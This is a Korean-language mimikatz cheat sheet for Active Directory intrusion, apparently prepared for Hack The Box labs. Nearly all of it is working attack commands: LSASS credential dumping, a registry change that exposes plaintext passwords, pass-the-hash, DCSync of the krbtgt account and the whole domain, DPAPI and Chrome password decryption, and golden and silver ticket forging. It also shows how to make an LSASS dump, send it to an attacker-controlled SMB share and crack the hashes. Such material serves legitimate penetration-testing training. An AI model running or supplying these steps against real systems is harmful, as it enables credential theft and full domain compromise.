# Mimikatz

# AD 내부침투 — mimikatz

---

## 개념

mimikatz는 Windows 자격증명 덤프의 사실상 표준 도구다. LSASS(Local Security Authority Subsystem Service) 프로세스 메모리에서 로그온한 사용자의 NTLM 해시, Kerberos 티켓, 평문 패스워드(WDigest 활성 시), DPAPI 키 등을 추출한다.

실행에는 SeDebugPrivilege가 필요하며, 이는 로컬 관리자 계정으로 실행하면 `privilege::debug` 명령으로 활성화할 수 있다. UAC가 활성화된 환경에서는 관리자 권한으로 실행된 프로세스(관리자로 실행)에서만 동작한다.

Windows 8.1/Server 2012 R2 이후부터 WDigest가 기본 비활성화되어 평문 패스워드 추출이 차단되었다. 그러나 레지스트리 수정으로 WDigest를 활성화한 뒤 피해자가 재로그인하면 이후 다시 평문 패스워드를 추출할 수 있다.

AV/EDR에서 mimikatz.exe나 LSASS 메모리 접근을 탐지하는 경우가 많다. 메모리 로드, 이름 변경, LSASS 덤프 후 오프라인 파싱 등 다른 방법을 시도할 수 있지만 탐지나 차단을 피한다고 보장할 수 없다.

---

## 기본 설정

`mimikatz.exe`는 Windows 기본 설치 파일이 아니다. 대상 Windows에 파일이 있을 때 관리자 권한 PowerShell을 열고, 파일이 있는 폴더에서 실행한다. 아래의 `privilege::debug` 같은 명령은 PowerShell이 아니라 실행 후 나타나는 `mimikatz #` 프롬프트에 입력한다. Mimikatz 파일이 없어도 아래의 **LSASS 메모리 덤프** 방법은 사용할 수 있다.

```powershell
# 대상 Windows: 관리자 권한 PowerShell
cd C:\Tools\mimikatz\x64   # 실제 mimikatz.exe가 있는 폴더로 변경
.\mimikatz.exe
```

```text
# mimikatz # 프롬프트에서 실행
privilege::debug
# -> Privilege '20' OK  (성공)
# -> ERROR kuhl_m_privilege_simple ; RtlAdjustPrivilege (20) c0000061 (실패 -> 관리자 권한 부족)

# 버전 확인
version

# 종료
exit
```

---

## LSASS 자격증명 덤프 (핵심)

가장 많이 쓰는 명령이다. 현재 로그온한 모든 사용자의 자격증명을 한 번에 출력한다.

```bash
# 전체 자격증명 덤프
sekurlsa::logonpasswords

# 출력 항목
# - Username, Domain
# - NTLM 해시 (msv 패키지)
# - SHA1 해시
# - 평문 패스워드 (WDigest 활성 시)
# - Kerberos 관련 자격증명 (티켓 추출 명령은 아래 절 참고)

# 특정 패키지만 (속도 빠름)
sekurlsa::msv          # MSV 자격증명 (NTLM 해시 등)
sekurlsa::wdigest      # WDigest 평문 패스워드
sekurlsa::kerberos     # Kerberos 자격증명
sekurlsa::tspkg        # TS 패키지
sekurlsa::credman      # 자격증명 관리자
sekurlsa::dpapi        # DPAPI 마스터 키
```

---

## WDigest 평문 패스워드 활성화 (Windows 10+)

Windows 10 이후 WDigest가 기본 비활성화되어 있다. 레지스트리 수정으로 다시 활성화하면 이후 로그인한 사용자의 평문 패스워드를 추출할 수 있다. 재부팅 없이 적용되지만, 현재 이미 로그인된 세션에는 효과가 없어 재로그인을 기다려야 한다.

```bash
:: mimikatz에서 직접 수정
misc::wdigest

:: 또는 레지스트리 직접 수정
reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest ^
  /v UseLogonCredential /t REG_DWORD /d 1

:: 확인
reg query HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential

:: 피해자 재로그인 후
sekurlsa::wdigest
```

---

## Kerberos 티켓 추출

```bash
# 모든 세션의 티켓을 kirbi 파일로 저장
sekurlsa::tickets /export

# 현재 세션 티켓 목록 + 저장
kerberos::list /export

# 특정 LUID 세션의 티켓 (klist 결과에서 LUID 확인)
sekurlsa::tickets /export /luid:0x1234

# TGT 확인: 출력에서 Server Name이 krbtgt인 항목 확인
sekurlsa::tickets
```

---

## Pass-the-Hash

```bash
# 새 프로세스 실행 (현재 세션 영향 없음)
sekurlsa::pth /user:Administrator /domain:corp.local /ntlm:<NTLM> /run:cmd.exe
sekurlsa::pth /user:john /domain:corp.local /ntlm:<NTLM> /run:powershell.exe

# 로컬 계정
sekurlsa::pth /user:Administrator /domain:. /ntlm:<NTLM> /run:cmd.exe

# AES 키 사용 (더 스텔스)
sekurlsa::pth /user:Administrator /domain:corp.local /aes256:<AES256> /run:cmd.exe
```

---

## SAM 덤프 (로컬 계정 해시)

```bash
# SYSTEM 권한으로 승격 후 SAM 덤프
token::elevate
lsadump::sam

# LSA secrets (서비스 계정 패스워드, 캐시된 크레덴셜 등)
lsadump::secrets

# 캐시된 도메인 자격증명 (오프라인 로그인 시 사용되는 자격증명)
lsadump::cache
```

---

## DCSync (원격 해시 추출)

DC에서 실행할 필요 없이, DCSync 권한(Domain Admin 또는 직접 부여된 복제 권한)으로 원격에서 해시를 추출한다.

```bash
# 특정 계정 해시
lsadump::dcsync /domain:corp.local /user:Administrator
lsadump::dcsync /domain:corp.local /user:krbtgt

# 전체 도메인 덤프
lsadump::dcsync /domain:corp.local /all /csv
```

---

## LSASS 메모리 덤프 (오프라인 파싱)

LSASS 덤프는 실행 중인 `lsass.exe`의 메모리를 파일로 저장한 것이다. 대상 Windows에서 덤프를 만들고 Kali/Pwnbox로 옮긴 뒤 `pypykatz`로 분석한다. 이 과정에는 대상의 관리자 권한이 필요하며, 보안 설정이나 AV/EDR이 덤프 생성을 차단할 수 있다. 대상 Windows에 `mimikatz.exe`가 없어도 아래 방법을 사용할 수 있다.

### 덤프 생성 — 대상 Windows

작업 관리자를 관리자 권한으로 열고 **Local Security Authority Process** 또는 세부 정보 탭의 `lsass.exe`를 우클릭해 **덤프 파일 만들기**를 선택한다. 완료 창에 표시되는 경로가 실제 저장 위치다. HTB 실습에서는 `C:\Users\HTB-ST~1\AppData\Local\Temp\lsass.DMP`로 표시되었다. 이후 명령의 폴더 경로는 자신의 완료 창에 표시된 값으로 바꾼다.

ProcDump가 있는 환경에서는 관리자 CMD에서 다음과 같이 생성할 수 있다. `-ma`는 전체 덤프, `-r`은 프로세스 복제본을 사용한 덤프다. 두 명령 중 하나를 실행한다.

```cmd
:: procdump (Sysinternals)
procdump.exe -ma lsass.exe lsass.dmp
procdump.exe -ma -r lsass.exe lsass.dmp
```

Windows 기본 파일인 `comsvcs.dll`을 이용할 수도 있다. 아래 PowerShell 명령은 LSASS의 실제 PID를 구한 뒤 덤프를 생성한다. `comsvcs.dll,` 뒤의 쉼표가 필요하다. 이 방식도 AV/EDR에 탐지될 수 있다.

```powershell
# 대상 Windows: 관리자 PowerShell
New-Item -ItemType Directory -Force C:\Temp | Out-Null
$lsassProcessId = (Get-Process lsass).Id
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $lsassProcessId C:\Temp\lsass.dmp full
```

CMD에서는 PID를 확인해 `<PID>`를 실제 숫자로 바꿔 넣는다. GUI 없이 `taskmgr.exe`를 실행하는 명령이 아니라 `rundll32.exe`로 덤프를 만드는 방법이다.

```cmd
tasklist | findstr lsass
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <PID> C:\Temp\lsass.dmp full
```

기존 `createdump` 명령도 아래에 남긴다. 다만 `createdump.exe`는 모든 Windows의 `.NET Framework` 경로에 기본 제공되는 도구가 아니므로, 실제 파일과 지원 옵션이 확인된 환경에서만 사용한다.

```cmd
:: createdump (.NET Runtime 포함 환경)
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\createdump.exe -u -f lsass.dmp <PID>
```

### SMB 공유로 전송 — Pwnbox와 대상 Windows

먼저 Pwnbox에서 SMB 공유를 연다. `susshare`가 공유 이름이고 `$HOME/Documents`가 파일이 저장될 Pwnbox 폴더다. 이 터미널은 전송이 끝날 때까지 켜 둔다. `<KALI_IP>`는 현재 Pwnbox의 VPN 주소로 바꾼다.

```bash
# Pwnbox 터미널 1
mkdir -p "$HOME/Documents"
sudo python3 /usr/share/doc/python3-impacket/examples/smbserver.py -smb2support susshare "$HOME/Documents"
```

작업 관리자로 덤프를 만들었다면 Windows CMD에서 **덤프 파일이 들어 있는 폴더**로 이동해 전송한다. `cd`에 `lsass.DMP`까지 넣으면 파일을 폴더처럼 열려고 하므로 실패한다. 아래는 HTB 실습에서 성공한 경로와 명령이다.

```cmd
:: 대상 Windows CMD: 작업 관리자가 표시한 폴더로 변경
cd /d "C:\Users\HTB-ST~1\AppData\Local\Temp"
:: 이동 전 원본 해시 확인
certutil -hashfile lsass.DMP SHA256
move lsass.DMP "\\<KALI_IP>\susshare"
```

`move`는 다른 컴퓨터의 공유로 파일을 보낸 뒤 원본을 지운다. 원본을 남기려면 PowerShell의 `Copy-Item`을 사용한다. 두 명령 모두 같은 SMB 공유로 파일을 전송한다. 한 실습에서 `Copy-Item`이 네트워크 오류를 내고 `move`가 성공했지만, 환경도 초기화되어 두 명령의 차이가 원인이라고 확인된 것은 아니다.

```powershell
# 대상 Windows: 원본을 남기는 전송 방법
Copy-Item -LiteralPath 'C:\Users\HTB-ST~1\AppData\Local\Temp\lsass.DMP' -Destination '\\<KALI_IP>\susshare\lsass.DMP'
```

다른 공유 이름이나 HTTP 업로드 방법은 [Windows → Linux 파일 전송](https://github.com/jaejun835/Cheat_Sheet/blob/main/common/file-transfer/windows-to-linux.md)에 정리한다.

### 덤프 확인과 분석 — Pwnbox

전송 중에 만들어진 파일은 아직 불완전할 수 있다. Windows 전송 명령이 끝난 뒤 파일 크기를 확인한다. 중요한 파일은 Windows 원본의 SHA-256과 Pwnbox의 `sha256sum` 값도 비교한다. `move`를 쓸 때는 원본이 지워지므로 Windows 해시를 **이동 전에** 확인해야 한다.

```bash
# Pwnbox 터미널 2: 전송 완료 후 확인 및 파싱
cd "$HOME/Documents"
ls -lh lsass.DMP
sha256sum lsass.DMP
pypykatz lsa minidump lsass.DMP
pypykatz lsa minidump lsass.DMP --json   # JSON 출력
```

`pypykatz` 출력의 `== MSV ==` 아래 `NT`는 평문 비밀번호가 아니라 32자리 16진수 NT 해시다. Vendor처럼 특정 계정의 `NT` 값을 확인한 뒤 Hashcat 모드 `1000`으로 크래킹한다. `lsass.DMP` 파일 자체를 Hashcat에 넣지 않는다. Hashcat 옵션과 워드리스트 사용법은 [Hashcat 치트시트](https://github.com/jaejun835/Cheat_Sheet/blob/main/common/password-cracking/hashcat.md)를 참고한다.

```bash
# Pwnbox: <NT_HASH>를 pypykatz가 출력한 실제 값으로 변경
hashcat -m 1000 '<NT_HASH>' /usr/share/wordlists/rockyou.txt
hashcat -m 1000 '<NT_HASH>' --show
```

---

## SAM/SYSTEM/SECURITY 하이브 분석

아래 레지스트리 하이브는 LSASS 메모리 덤프와 다른 파일이다. SAM/SYSTEM으로 로컬 계정 해시를, SECURITY를 추가해 LSA Secrets 등을 분석한다. 자세한 절차는 [SAM/SYSTEM 덤프](https://github.com/jaejun835/Cheat_Sheet/blob/main/windows/privilege-escalation/sam-system-dump.md)를 참고한다.

```cmd
:: 타겟 Windows 관리자 CMD에서 레지스트리 하이브 저장
reg save HKLM\SYSTEM system.hive
reg save HKLM\SAM sam.hive
reg save HKLM\SECURITY security.hive
:: 파일을 Kali로 전송 후
```

```bash
# Kali에서 hive 파일 파싱
impacket-secretsdump -system system.hive -sam sam.hive -security security.hive LOCAL
```

---

## 자격증명 관리자 덤프

```bash
# Windows 자격증명 저장소
sekurlsa::credman

# DPAPI 마스터 키 (브라우저 저장 패스워드 복호화에 사용)
sekurlsa::dpapi

# 시스템 DPAPI 키 추출
lsadump::dpapi /system

# 사용자 DPAPI 보호 데이터 복호화
dpapi::cred /in:C:\Users\john\AppData\Roaming\Microsoft\Credentials\<GUID>
dpapi::chrome /in:"%localappdata%\Google\Chrome\User Data\Default\Login Data"
```

---

## Golden / Silver Ticket 생성

```bash
# Golden Ticket 생성 + 주입
kerberos::golden /user:Administrator /domain:corp.local ^
  /sid:S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX ^
  /krbtgt:<KRBTGT_NTLM> ^
  /id:500 /groups:512,513,518,519,520 /ptt

# Silver Ticket 생성 + 주입
kerberos::golden /user:Administrator /domain:corp.local ^
  /sid:S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX ^
  /target:server01.corp.local ^
  /service:CIFS ^
  /rc4:<서비스계정_NTLM> /ptt
```

---

## 원격 실행 (Linux)

```bash
# impacket-secretsdump (자격증명 있을 때)
impacket-secretsdump corp.local/Administrator:'Password1!'@<IP>

# NTLM 해시로
impacket-secretsdump -hashes :<NTLM> corp.local/Administrator@<IP>

# Kerberos 인증
export KRB5CCNAME=admin.ccache
impacket-secretsdump -k -no-pass corp.local/Administrator@dc.corp.local

# 특정 계정만
impacket-secretsdump -just-dc-user krbtgt corp.local/Administrator:'Password1!'@<DC_IP>
```

---

## 출력 해석

```
# sekurlsa::logonpasswords 출력 예시
Authentication Id : 0 ; 996 (00000000:000003e4)
Session           : Service from 0
User Name         : CORP$               <- 컴퓨터 계정
Domain            : CORP
...
         * Username : john
         * Domain   : CORP
         * NTLM     : <32자리 16진수 = 16바이트 NT 해시>
         * SHA1     : <40자리 16진수 = 20바이트 SHA1 값>
         * Password : (null)            <- WDigest 비활성 시
         * Password : Password1!       <- WDigest 활성 시 평문
```

Mimikatz의 `NTLM`과 Pypykatz의 `== MSV ==` 아래 `NT`는 같은 종류의 NT 해시다. 해시 자체는 비밀번호가 아니며, 평문이 출력되지 않았다면 [Hashcat 치트시트](https://github.com/jaejun835/Cheat_Sheet/blob/main/common/password-cracking/hashcat.md)의 NTLM 모드 `1000`으로 크래킹을 시도한다.

---

## 흐름

관리자 권한 셸 확보 → privilege::debug → sekurlsa::logonpasswords → 해시/티켓 추출 → PtH / PtT / DCSync → 권한 상승

오프라인 분석: 대상 Windows에서 `lsass.DMP` 생성 → Pwnbox로 전송 → `pypykatz lsa minidump` → `MSV`의 `NT` 확인 → 필요하면 `hashcat -m 1000`으로 크래킹
